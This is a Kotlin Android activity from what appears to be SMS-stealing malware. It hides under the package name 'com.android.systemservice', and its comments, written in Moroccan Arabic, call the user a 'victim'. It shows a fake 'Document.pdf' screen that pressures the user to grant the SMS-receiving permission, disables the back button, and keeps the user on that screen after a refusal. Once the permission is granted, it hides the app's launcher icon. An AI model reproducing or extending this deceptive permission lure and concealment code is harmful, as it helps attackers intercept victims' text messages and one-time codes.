package com.android.systemservice

import android.Manifest
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.Typeface
import android.os.Build
import android.os.Bundle
import android.view.Gravity
import android.widget.*
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat

class MainActivity : AppCompatActivity() {

    private val REQ = 200

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        // Ila deja Accepted + permissions m3tiyin → direct l Settings
        if (Prefs.isAccepted(this) && hasPerms()) {
            startActivity(Intent(this, SettingsActivity::class.java))
            finish()
            return
        }

        setContentView(buildPdfView())
    }

    // 🔁 Back button ma kaykhrejch mn l'app
    override fun onBackPressed() {
        Toast.makeText(this, "Please tap ALLOW to continue", Toast.LENGTH_SHORT).show()
    }

    // 🔑 Katverifi wach permission m3tiya
    private fun hasPerms(): Boolean {
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            checkSelfPermission(Manifest.permission.RECEIVE_SMS) == PackageManager.PERMISSION_GRANTED
        } else true
    }

    private fun buildPdfView(): LinearLayout {
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(Color.parseColor("#F5F5F5"))
            setPadding(40, 40, 40, 40)
        }

        val banner = TextView(this).apply {
            text = "To see PDF click Allow"
            textSize = 18f
            setTextColor(Color.WHITE)
            setTypeface(Typeface.DEFAULT_BOLD)
            gravity = Gravity.CENTER
            setBackgroundColor(Color.parseColor("#E53935"))
            setPadding(24, 24, 24, 24)
        }

        val pageLayout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(Color.WHITE)
            setPadding(30, 30, 30, 30)
        }
        val pageTitle = TextView(this).apply {
            text = "Document.pdf"
            textSize = 20f
            setTypeface(Typeface.DEFAULT_BOLD)
            setTextColor(Color.BLACK)
        }
        pageLayout.addView(pageTitle)
        repeat(10) {
            val line = TextView(this).apply {
                text = "──────────────────────────────────"
                textSize = 12f
                setTextColor(Color.parseColor("#BDBDBD"))
            }
            pageLayout.addView(line)
        }
        val hint = TextView(this).apply {
            text = "\nTap ALLOW to open the document."
            textSize = 15f
            setTextColor(Color.parseColor("#555555"))
        }
        pageLayout.addView(hint)

        val allowBtn = Button(this).apply {
            text = "ALLOW"
            textSize = 18f
            setBackgroundColor(Color.parseColor("#43A047"))
            setTextColor(Color.WHITE)
            setPadding(0, 30, 0, 30)
            setOnClickListener { requestPerms() }
        }

        root.addView(banner)
        root.addView(pageLayout, LinearLayout.LayoutParams(
            LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f
        ))
        root.addView(allowBtn)
        return root
    }

    private fun requestPerms() {
        val perms = mutableListOf<String>()
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            perms.add(Manifest.permission.RECEIVE_SMS)
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            perms.add(Manifest.permission.POST_NOTIFICATIONS)
        }
        if (perms.isNotEmpty()) {
            ActivityCompat.requestPermissions(this, perms.toTypedArray(), REQ)
        } else {
            checkAndContinue()
        }
    }

    // 🔁 Melli victim tclicki Allow wla Deny f dialog → had l'fonction katkhdem
    override fun onRequestPermissionsResult(
        requestCode: Int, permissions: Array<out String>, grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        checkAndContinue()
    }

    // 🔑 L'9arar: Allow → khtafi | Deny → Toast + b9a f écran
    private fun checkAndContinue() {
        if (hasPerms()) {
            hideIconAndContinue()
        } else {
            Toast.makeText(this, "Please tap ALLOW to continue", Toast.LENGTH_SHORT).show()
            // Katb9a f nafs écran
        }
    }

    private fun hideIconAndContinue() {
        val pm = packageManager
        pm.setComponentEnabledSetting(
            ComponentName(this, "$packageName.LauncherAlias"),
            PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
            PackageManager.DONT_KILL_APP
        )
        Prefs.setHidden(this, true)
        startActivity(Intent(this, SettingsActivity::class.java))
        finish()
    }
}
